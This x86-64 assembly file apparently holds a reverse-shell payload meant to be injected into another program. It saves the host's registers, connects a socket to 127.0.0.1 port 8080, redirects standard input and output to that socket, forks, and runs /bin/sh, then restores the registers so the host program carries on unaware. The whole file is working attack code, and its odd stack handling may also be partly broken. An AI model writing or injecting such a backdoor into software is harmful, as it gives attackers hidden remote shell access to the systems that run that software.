%define AF_INET      2
%define SOCK_STREAM  1
%define SYS_READ     0
%define SYS_WRITE    1
%define SYS_CLOSE    3
%define SYS_SOCKET   41
%define SYS_CONNECT  42
%define SYS_EXIT     60

section .text
    global _start

_start:
    ; 1. Save all general-purpose registers and flags
    pushfq
    push rax
    push rbx
    push rcx
    push rdx
    push rsi
    push rdi
    push rbp
    push r8
    push r9
    push r10
    push r11
    push r12
    push r13
    push r14
    push r15

    ; --- YOUR INJECTED CODE HERE ---
    ; Avoid overwriting memory at or above original rsp!
    ; If you need local stack space, sub rsp, <bytes> and add rsp, <bytes> before restoring.

		jmp _push_filename

_connect:
    ; 1. socket(AF_INET, SOCK_STREAM, 0)
    pop r13
    mov r14, [r13]
    shl r14, 8
    xor r13, r13
    push SYS_SOCKET
    pop rax
    push AF_INET
    pop rdi
    push SOCK_STREAM
    pop rsi              ; nicht relevant für den Stack
    xor rdx, rdx
    syscall
    test rax, rax
    mov r12, rax                ; save sockfd
    push rsp
    pop  r15
    add rsp, 8
    push AF_INET  ; +0  529
    add rsp, 10   
    push 0x901f   ; +2  531
    add rsp, 10
    push  0x0100007f ; +4
    add rsp, 14      
    push 0          ; + 8
    sub rsp, 10
    mov rax, SYS_CONNECT
    mov rdi, r12
    mov rsi, rsp
    mov rdx, 16
     syscall
 

; nicht relevant für den Stack
     xor rax, rax
     mov rdi, r12
     push 0x00 
     pop rsi
     push 33
     pop rax
     syscall
     xor rax, rax
     mov rdi, r12
     push 0x01 
     pop rsi
     push 33
     pop rax
     syscall	
     xor rax, rax
     mov rdi, r12
     push 0x02 
     pop rsi
     push 33
     pop rax
     syscall
     push 57
     pop rax
     syscall
     cmp rax, 0
     jne _parent     
; nicht relevant für den Stack
     push r14
     inc  rsp
     xor byte [rsp +7], 0x02
     mov r13, rsp
     xor rax, rax
     push 0x00
     push 0x00
     pop rsi
     pop rdx
     push 59
     pop  rax
     mov rdi, r13
     syscall
_parent:
	xor rax, rax
        xor r13, r13
	xor rdi, rdi
	xor rdx, rdx,
	xor rsi, rsi,
	xor r14, r14,
	push r15
	pop  rsp
	pop r15
    	pop r14
    	pop r13
    	pop r12
    	pop r11
    	pop r10
    	pop r9
    	pop r8
    	pop rbp
    	pop rdi
    	pop rsi
    	pop rdx
    	pop rcx
    	pop rbx
    	pop rax
    	popfq
        nop
        nop
        nop
        nop
        nop
	
_push_filename:  call _connect
        path:  db "/bin/sh"



    ; 2. Restore everything in exact reverse order


 
